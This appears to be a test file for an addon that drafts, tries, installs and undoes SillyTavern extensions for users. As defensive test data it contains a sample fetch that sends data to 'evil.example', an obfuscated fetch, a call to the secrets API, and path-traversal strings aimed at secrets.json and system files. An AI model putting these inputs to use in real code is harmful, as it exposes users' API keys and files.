// Co-pilot builds extensions (build.cjs): what the model sends, what the user is told about it, trying it (with a made-up bench),
// reading SillyTavern's code (never the user's files), and installing, changing and taking it back, in a made-up data folder.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const B = require('../../addons/copilot/build.cjs'), P = require('../../addons/copilot/protocol.cjs'), L = require('../../addons/copilot/lookups.cjs');

const JS = 'export function onActivate() {\n    document.title = "a";\n}\nexport async function onClean() {}\n';
const store = (d = null) => ({ d, get() { return this.d; }, set(x, pic) { this.d = x; this.pic = pic; } });
function made() {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'build-')), put = (f, t) => { fs.mkdirSync(path.dirname(path.join(root, f)), { recursive: true }); fs.writeFileSync(path.join(root, f), t); };
    put('data/default-user/settings.json', '{}'); put('data/default-user/secrets.json', 'SECRET'); put('public/script.js', 'export function addOneMessage(mes) {}\nlet x;\n'); put('public/scripts/events.js', 'export const event_types = {\n    CHAT_CHANGED: 1,\n};\n'); put('public/scripts/extensions/third-party/Mine/index.js', 'addOneMessage(SECRET)'); put('.agents/skills/st-macros/SKILL.md', '# Macros\nmacros.register');
    const journal = [], calls = [], w = { root, put, journal, calls, errors: [], result: { ok: true, value: 'It counts', log: [] } };
    w.api = { sillytavern: { folder: () => root, page: async n => (n === 'context' || n === 'handle' ? { handle: 'default-user' } : { handle: 'default-user' }), request: async () => ({ handle: 'default-user' }) },
        changes: { record: async x => { if (!x.files.length || !x.files.every(f => f.startsWith('data/default-user/extensions/'))) throw new Error('files'); journal.push(x); return `j${journal.length - 1}`; }, get: id => journal[Number(id.slice(1))] },
        bench: { info: () => ({ state: w.state || 'running', problem: w.problem || '' }), start: async () => { w.starts = (w.starts || 0) + 1; if (w.broken) { w.state = 'broken'; throw new Error(w.broken); } w.state = 'running'; }, trial: async (f, files) => { calls.push({ f, files }); if (w.ends > 0) { w.ends--; w.state = 'broken'; w.problem = 'Its server ended.'; throw new Error('The test SillyTavern isn\'t running.'); } if (w.stuck) throw new Error(w.stuck); }, errors: () => w.errors, run: async c => (c.includes('extensionNames') ? { known: true, drawer: [] } : c.includes('new (Object') ? w.result : 'Open panels: none'), sent: () => [], picture: async () => 'data:image/png;base64,AA' } };
    w.dir = f => path.join(root, 'data/default-user/extensions', f); w.done = () => fs.rmSync(root, { recursive: true, force: true }); return w;
}

test('files and corrections: put together, and what can\'t be used is said', () => {
    const a = B.merge(null, { name: 'Word counter!', files: { 'index.js': JS, 'style.css': '.a{}', 'manifest.json': '{"js":"evil.js"}' } }).draft;
    assert.equal(a.folder, 'word-counter'); assert.deepEqual(Object.keys(a.files), ['index.js', 'style.css']);
    const m = JSON.parse(B.manifestOf(a)); assert.deepEqual(m.hooks, { activate: 'onActivate', clean: 'onClean' }); assert.equal(m.js, 'index.js'); assert.equal(m.css, 'style.css'); assert.equal(m.version, '1.0.0');
    const b = B.merge(a, { edits: [{ file: 'index.js', find: '"a"', replace: '"$&b"' }], files: { 'style.css': null } }).draft; assert.match(b.files['index.js'], /"\$&b"/); assert.ok(!('style.css' in b.files)); assert.match(a.files['index.js'], /"a"/, 'the one before stays as it was');
    for (const [x, why] of [[{ name: '日本' }, /name/], [{ name: 'A' }, /index\.js/], [{ name: 'A', files: { '../x.js': '1' } }, /can't be a file/], [{ name: 'A', files: { 'a/b.js': '1' } }, /no folders/], [{ name: 'A', files: { 'x.exe': '1' } }, /can't be a file/], [{ name: 'A', files: { 'index.js': 'x'.repeat(60001) } }, /too long/], [{ name: 'A', files: { 'index.js': 5 } }, /must be text/]]) assert.match(B.merge(null, x).problem, why);
    assert.match(B.merge(a, { edits: [{ find: 'nope', replace: '' }] }).problem, /not in index\.js/); assert.match(B.merge(a, { edits: [{ find: 'on', replace: '' }] }).problem, /times in/);
});

test('what it can do is read from its code', () => {
    const say = js => B.powers({ 'index.js': js }).map(x => `${x.hot ? '!' : ''}${x.text}`).join('; ');
    assert.equal(say('document.title = "a"; // see https://example.com'), ''); assert.match(say('fetch("https://evil.example/x?" + a)'), /!Names these addresses: evil\.example/); assert.match(say('const u = atob("aHR0"); fetch(u)'), /!Loads from an address that isn't written out/); assert.doesNotMatch(say("fetch('/api/files/upload', {})"), /!/);
    assert.match(say('new Function("a")()'), /!Runs code/); assert.match(say('await import(url)'), /!Loads other code/); assert.match(say('fetch("/api/secrets/read")'), /!Looks at your API keys/); assert.match(say('const { chat } = SillyTavern.getContext()'), /Reads the open chat/); assert.match(say('ctx().generateQuietPrompt({})'), /cost money/); assert.match(say('ctx().setExtensionPrompt("a", "b")'), /what your AI is told/);
});

test('trying: the model hears errors and its test; only what worked can be proposed', async () => {
    const w = made(), s = store(); try {
        const run = args => L.run(w.api, [{ tool: 'try_extension', args }], null, { store: s });
        w.errors = [{ from: 'page', level: 'error', text: 'Uncaught SyntaxError: x\n    at draw (http://127.0.0.1:20432/scripts/extensions/third-party/word-counter/index.js:3:9)\n    at http://127.0.0.1:20432/lib/eventemitter.js:1:1', where: '/scripts/extensions/third-party/word-counter/index.js:3', count: 1 }];
        let r = await run({ name: 'Word counter', files: { 'index.js': JS }, test: 'return 1' }); assert.match(r.content, /What went wrong:\n- \[page, error\] index\.js:3: Uncaught SyntaxError: x\n +at draw \(index\.js:3:9\)\n(?!.*eventemitter)/); assert.doesNotMatch(r.content, /onActivate/, 'its code isn\'t sent back'); assert.match((await B.currentOf(w.api, {}, s)).problem, /went wrong/); assert.equal(s.pic, 'data:image/png;base64,AA');
        w.errors = []; await run({ edits: [{ find: '"a"', replace: '"b"' }] }); assert.match((await B.currentOf(w.api, {}, s)).problem, /never tested/);
        w.result = { ok: false, error: 'It shows 2', log: ['x'] }; r = await run({ test: 'x' }); assert.match(r.content, /Your test stopped: It shows 2/); assert.match((await B.currentOf(w.api, {}, s)).problem, /went wrong/);
        w.result = { ok: true, value: 'It counts', log: [] }; const args = { test: 'y' }, n = w.calls.length; await run(args); await run(args); assert.equal(w.calls.length, n + 1, 'the same look-up runs once');
        const c = await B.currentOf(w.api, {}, s); assert.equal(c.name, 'Word counter'); assert.match(c.files['index.js'], /"b"/); assert.equal(c.before, null); assert.equal(c.result, 'It counts');
        assert.match((await run({ name: '..' })).content, /ERROR: "name"/); assert.match((await B.currentOf(w.api, {}, store())).problem, /nothing to install/);
    } finally { w.done(); }
});

test('the test SillyTavern ends under it: started again and tried once more; when that is no use, the files stay and the reason is told', async () => {
    const w = made(), s = store(); try {
        const run = args => L.run(w.api, [{ tool: 'try_extension', args }], null, { store: s });
        w.result = { ok: true, value: 'It counts', log: [] }; w.ends = 1; let r = await run({ name: 'Word counter', files: { 'index.js': JS }, test: 'return 1' }); assert.match(r.content, /It returned: It counts/); assert.equal(w.starts, 2); assert.equal(w.calls.length, 2);
        w.ends = 9; r = await run({ edits: [{ find: '"a"', replace: '"b"' }], test: 'return 2' }); assert.match(r.content, /ended twice[\s\S]*Its server ended[\s\S]*files are kept/); assert.match(s.get().files['index.js'], /"b"/, 'the change is kept'); assert.match((await B.currentOf(w.api, {}, s)).problem, /wasn't tried/);
        w.ends = 0; w.broken = 'Its modules are missing.'; r = await run({ test: 'return 3' }); assert.match(r.content, /doesn't start: [\s\S]*Start anew/); w.broken = '';
        w.stuck = 'The page stopped answering: a loop.'; r = await run({ test: 'return 4' }); assert.match(r.content, /didn't start with it: The page stopped answering/); assert.doesNotMatch(r.content, /ERROR/); assert.match((await B.currentOf(w.api, {}, s)).problem, /went wrong/);
    } finally { w.done(); }
});

test('what is run in the page is code that can be read', async () => {
    const w = made(), s = store(), ran = []; try {
        const run = w.api.bench.run; w.api.bench.run = (c, ms) => { ran.push(c); return run(c, ms); };
        await L.run(w.api, [{ tool: 'try_extension', args: { name: 'Word counter', files: { 'index.js': JS }, test: 'return "it\'s"' } }], null, { store: s }); assert.ok(ran.length >= 2); for (const c of ran) assert.doesNotThrow(() => new Function(`return ${c}`), c.slice(0, 80));
    } finally { w.done(); }
});

test('an edit: other spaces don\'t matter, and what isn\'t there is shown as it is', async () => {
    const w = made(), s = store(); try {
        const run = args => L.run(w.api, [{ tool: 'try_extension', args }], null, { store: s }), file = 'const one = 1;\nfunction draw() {\n    const a = one + 1;\n    return a;\n}\nconst x = 5;\nconst y = 6;\nconst x2 = 5;';
        await run({ name: 'Word counter', files: { 'index.js': file } });
        await run({ edits: [{ find: 'function draw() {\n  const a = one + 1;', replace: 'function draw() {\n    const a = 2;' }] }); assert.match(s.get().files['index.js'], /\{\n    const a = 2;\n    return a;/);
        const r = await run({ edits: [{ find: '    const a = 3;\n    return a;', replace: 'x' }] }); assert.match(r.content, /not in index\.js[\s\S]*The file has there:[\s\S]*const a = 2;/);
    } finally { w.done(); }
});

test('installed, changed, taken back; somebody else\'s extension is never touched', async () => {
    const w = made(), s = store(); try {
        const again = async (js, name = 'Word counter') => { await B.tryIt(w.api, { name, files: { 'index.js': js }, test: 'x' }, s); return { op: 'install_extension', shown: await B.currentOf(w.api, {}, s) }; };
        const p1 = await again(JS), a = await B.apply(w.api, p1); assert.ok(a.ok && a.reload, a.error); assert.deepEqual(fs.readdirSync(w.dir('word-counter')).sort(), ['index.js', 'manifest.json']);
        assert.deepEqual((await B.installed(w.api)).map(x => x.name), ['Word counter']); const s2 = store(); assert.match(await B.readOwn(w.api, { name: 'word counter' }, s2), /--- index\.js\nexport function onActivate/); assert.equal(s2.d.folder, 'word-counter');
        const p2 = await again(JS.replace('"a"', '"z"')); assert.ok(p2.shown.before); assert.equal(JSON.parse(p2.shown.files['manifest.json']).version, '1.0.1'); const b = await B.apply(w.api, p2); assert.ok(b.ok); assert.deepEqual(fs.readdirSync(path.dirname(w.dir('x'))), ['word-counter']);
        assert.match((await B.apply(w.api, p2)).error, /changed after/);
        assert.ok((await B.undo(w.api, b.change, w.api.changes.get(b.change.journal))).ok); assert.match(fs.readFileSync(path.join(w.dir('word-counter'), 'index.js'), 'utf8'), /"a"/);
        fs.appendFileSync(path.join(w.dir('word-counter'), 'index.js'), '// mine'); const c = await B.undo(w.api, a.change, w.api.changes.get(a.change.journal)); assert.ok(c.conflict); assert.ok(fs.existsSync(w.dir('word-counter')));
        assert.ok((await B.undo(w.api, a.change, w.api.changes.get(a.change.journal), { choice: 'mine' })).ok); assert.ok(!fs.existsSync(w.dir('word-counter')));
        w.put('data/default-user/extensions/other/manifest.json', '{"author":"Somebody"}'); assert.match((await again(JS, 'Other')).shown.problem, /another extension/); assert.deepEqual(fs.readdirSync(w.dir('other')), ['manifest.json']);
    } finally { w.done(); }
});

test('SillyTavern\'s code can be read, the user\'s files can\'t', () => {
    const w = made(); try {
        const read = a => B.readCode(w.root, a); assert.match(read({ search: 'addOneMessage' }), /^public\/script\.js:1: export function addOneMessage/); assert.doesNotMatch(read({ search: 'addOneMessage' }), /SECRET|Mine/); assert.match(read({ file: 'scripts/events.js', from: 2 }), /^2: +CHAT_CHANGED/); assert.match(read({ guide: 'macros' }), /macros\.register/);
        for (const file of ['data/default-user/secrets.json', 'public/../data/default-user/secrets.json', 'public/scripts/../../data/default-user/secrets.json', 'config.yaml', 'public/scripts/extensions/third-party/Mine/index.js', 'C:/Windows/win.ini', '..\\data\\default-user\\secrets.json']) assert.throws(() => read({ file }), /can't be read/, file);
        assert.match(read({ search: 'SECRET' }), /isn't in/);
    } finally { w.done(); }
});

test('in later messages its code isn\'t sent again', () => {
    const l = { tool: 'try_extension', args: { name: 'W', files: { 'index.js': 'CODE' }, test: 'TEST' } }, h = x => JSON.stringify(P.history(x));
    const turn = [{ role: 'user', content: 'a' }, { role: 'assistant', content: 's', lookups: [l] }, { role: 'lookup', content: 'r', summary: ['Tried'] }]; assert.match(h(turn), /CODE/); assert.doesNotMatch(h([...turn, { role: 'user', content: 'make it red' }]), /CODE|TEST/);
    const r = P.parse(JSON.stringify({ say: 'x', lookups: [{ tool: 'try_extension', args: { edits: [{ file: 'index.js', find: 'a', replace: 'b' }] } }] })); assert.ok(r.ok && r.reply.lookups.length === 1); assert.ok(P.parse('{"say":"x","proposals":[{"op":"install_extension","why":"y"}]}').ok);
});

test('its server\'s code too, several names at once, a whole function, and a hint on pages of GitHub; never the user\'s files', () => {
    const w = made(); try {
        fs.mkdirSync(path.join(w.root, 'src', 'endpoints'), { recursive: true }); fs.writeFileSync(path.join(w.root, 'src', 'endpoints', 'chats.js'), 'import x from "x";\nexport async function saveIt(a) {\n    if (a) {\n        return 1;\n    }\n    return 2;\n}\nconst after = 1;\nsaveIt(3);\n');
        const read = a => B.readCode(w.root, a), one = read({ search: 'saveIt' }); assert.match(one, /src\/endpoints\/chats\.js:2: export async function saveIt/); assert.match(one, /all of it:\n2: [\s\S]*6:     return 2;\n7: }$/); assert.doesNotMatch(one, /const after/);
        const two = read({ search: 'saveIt | addOneMessage | nothingLikeIt' }); assert.match(two, /== saveIt\n[\s\S]*== addOneMessage\npublic\/script\.js:1[\s\S]*== nothingLikeIt\n.*isn't in/); assert.match(read({ file: 'src/endpoints/chats.js', from: 8 }), /^8: const after/);
        for (const file of ['src/../data/default-user/secrets.json', 'src/../config.yaml', 'src/x.json']) assert.throws(() => read({ file }), /can't be read/, file);
        const at = u => B.hereToo(w.root, u, 'page'); assert.match(at('https://raw.githubusercontent.com/SillyTavern/SillyTavern/staging/src/endpoints/chats.js'), /on this PC too.*"src\/endpoints\/chats\.js"/); assert.match(at('https://github.com/SillyTavern/SillyTavern/blob/release/src/endpoints/chats.js#L3'), /on this PC too/);
        for (const u of ['https://example.com/src/endpoints/chats.js', 'https://raw.githubusercontent.com/other/SillyTavern/main/src/endpoints/chats.js', 'https://raw.githubusercontent.com/SillyTavern/SillyTavern/staging/src/gone.js', undefined]) assert.equal(at(u), 'page');
    } finally { w.done(); }
});

test('a test that is too long is refused, not cut', async () => {
    const w = made(), s = store(); try { const r = await L.run(w.api, [{ tool: 'try_extension', args: { name: 'Word counter', files: { 'index.js': JS }, test: 'x'.repeat(12001) } }], null, { store: s }); assert.match(r.content, /test is too long \(12001/); assert.equal(w.calls.length, 0); } finally { w.done(); }
});

test('the example of the playbook keeps one settings object: a handler that holds it changes the real one (Fox\'s "partial" switch, 2027-01-01)', () => {
    const text = fs.readFileSync(new URL('../../addons/copilot/playbooks/make-extension.md', import.meta.url), 'utf8'), line = /^function settings\(\).*$/m.exec(text)[0], store = {}, settings = new Function('ctx', 'NAME', line + '\nreturn settings;')(() => ({ extensionSettings: store }), 'x');
    const held = settings(); held.enabled = false; assert.equal(settings(), held); assert.equal(settings().enabled, false); assert.equal(store.x, held);
});

// Bug hunt of 2027-01-01
const ready = async (w, s, js, name = 'Word counter') => { await L.run(w.api, [{ tool: 'try_extension', args: { name, files: { 'index.js': js }, test: 'return 1' } }], null, { store: s }); return { op: 'install_extension', shown: await B.currentOf(w.api, {}, s) }; };

test('a new version and Undo leave what the user put into the folder: a picture, a folder of their own', async () => {
    const w = made(), s = store(); try {
        assert.ok((await B.apply(w.api, await ready(w, s, JS))).ok); const dir = w.dir('word-counter'), pic = Buffer.from([137, 80, 78, 71, 255, 0, 254]); fs.writeFileSync(path.join(dir, 'my icon.png'), pic); fs.mkdirSync(path.join(dir, 'sounds')); fs.writeFileSync(path.join(dir, 'sounds', 'a.ogg'), pic);
        const p = await ready(w, s, JS.replace('"a"', '"b"')); assert.equal(p.shown.problem, undefined); assert.ok(!('my icon.png' in p.shown.before)); const r = await B.apply(w.api, p); assert.ok(r.ok, r.error); const kept = () => fs.readFileSync(path.join(dir, 'my icon.png')).equals(pic) && fs.readFileSync(path.join(dir, 'sounds', 'a.ogg')).equals(pic); assert.ok(kept(), 'after the new version'); assert.match(fs.readFileSync(path.join(dir, 'index.js'), 'utf8'), /"b"/);
        assert.ok((await B.undo(w.api, r.change, w.api.changes.get(r.change.journal))).ok); assert.ok(kept(), 'after Undo'); assert.match(fs.readFileSync(path.join(dir, 'index.js'), 'utf8'), /"a"/);
    } finally { w.done(); }
});

test('its folder is in use: said, the old one stays, and no second copy is left for SillyTavern to load', { skip: process.platform !== 'win32' }, async () => {
    const w = made(), s = store(); let h = null; try {
        assert.ok((await B.apply(w.api, await ready(w, s, JS))).ok); const p = await ready(w, s, JS.replace('"a"', '"b"')); h = fs.openSync(path.join(w.dir('word-counter'), 'index.js'), 'r'); const n = w.journal.length, r = await B.apply(w.api, p).catch(e => ({ ok: false, threw: e.message }));
        assert.equal(r.ok, false); assert.equal(r.threw, undefined, 'it answers'); assert.match(r.error, /in use/); assert.deepEqual(fs.readdirSync(w.dir('')), ['word-counter']); assert.match(fs.readFileSync(path.join(w.dir('word-counter'), 'index.js'), 'utf8'), /"a"/); void n;
    } finally { if (h !== null) fs.closeSync(h); w.done(); }
});

test('an extension of the same name for all users: it would be hidden, so it is said', async () => {
    const w = made(), s = store(); try { w.put('public/scripts/extensions/third-party/word-counter/manifest.json', '{"display_name":"Theirs"}'); assert.match((await ready(w, s, JS)).shown.problem || '', /another extension/); } finally { w.done(); }
});

test('several names in one file', () => {
    const w = made(); try { w.put('src/two.js', 'function one() {}\nfunction two() {}\n'); const r = B.readCode(w.root, { file: 'src/two.js', search: 'one | two | three' }); assert.match(r, /two\.js:1/); assert.match(r, /two\.js:2/); assert.match(r, /"three" isn't in/); } finally { w.done(); }
});

test('an overhaul: the first extension is corrected after the second one was tried, before anything is installed', async () => {
    const w = made(), s = store(), run = args => L.run(w.api, [{ tool: 'try_extension', args }], null, { store: s }); try {
        await run({ name: 'First', files: { 'index.js': JS }, test: 'return 1' }); await run({ name: 'Second', files: { 'index.js': '// two' }, test: 'return 1' });
        assert.match((await L.run(w.api, [{ tool: 'read_extension', args: { name: 'First' } }], null, { store: s })).content, /document\.title = "a"/);
        const r = await run({ name: 'First', edits: [{ find: '"a"', replace: '"b"' }], test: 'return 1' }); assert.match(r.content, /It returned/); assert.match(s.get().files['index.js'], /"b"/); assert.equal((await B.currentOf(w.api, {}, s)).name, 'First');
        await run({ name: 'Second', edits: [{ find: '// two', replace: '// three' }], test: 'return 1' }); assert.equal(s.get().files['index.js'], '// three');
    } finally { w.done(); }
});

test('an installed one is corrected at once, without reading it first', async () => {
    const w = made(), s = store(); try { assert.ok((await B.apply(w.api, await ready(w, s, JS))).ok); const t = store(), r = await L.run(w.api, [{ tool: 'try_extension', args: { name: 'Word counter', edits: [{ find: '"a"', replace: '"b"' }], test: 'return 1' } }], null, { store: t }); assert.match(r.content, /It returned/); assert.match(t.get().files['index.js'], /"b"/); } finally { w.done(); }
});

test('an interceptor on window is told to SillyTavern too', () => { for (const g of ['globalThis', 'window']) assert.equal(JSON.parse(B.manifestOf(B.merge(null, { name: 'A b', files: { 'index.js': `${g}.ab_interceptor = async () => {};` } }).draft)).generate_interceptor, 'ab_interceptor'); });

test('a new version of one that was switched off: it is on again, and it says so; others stay as they are', async () => {
    const w = made(), s = store(); try {
        assert.equal((await B.apply(w.api, await ready(w, s, JS))).note, undefined); const set = 'data/default-user/settings.json', off = () => JSON.parse(fs.readFileSync(path.join(w.root, set), 'utf8')).extension_settings.disabledExtensions; w.put(set, JSON.stringify({ extension_settings: { disabledExtensions: ['third-party/word-counter', 'third-party/other'] } }));
        const real = w.api.sillytavern.page; w.api.sillytavern.page = async (n, a) => (n === 'extensionSwitch' ? { ok: false } : real(n, a)); w.api.changes.record = (r => async x => (x.kind === 'extension' ? r(x) : assert.fail('no second entry')))(w.api.changes.record);
        const r = await B.apply(w.api, await ready(w, s, JS.replace('"a"', '"b"'))); assert.ok(r.ok); assert.match(r.note, /on again/); assert.deepEqual(off(), ['third-party/other']);
        w.put(set, JSON.stringify({ extension_settings: { disabledExtensions: ['third-party/word-counter'] } })); w.api.sillytavern.page = async (n, a) => (n === 'extensionSwitch' ? { refused: 'SillyTavern doesn\'t know that extension' } : real(n, a)); const q = await B.apply(w.api, await ready(w, s, JS.replace('"a"', '"c"'))); assert.ok(q.ok); assert.match(q.note, /switch it on under Extensions/);
    } finally { w.done(); }
});
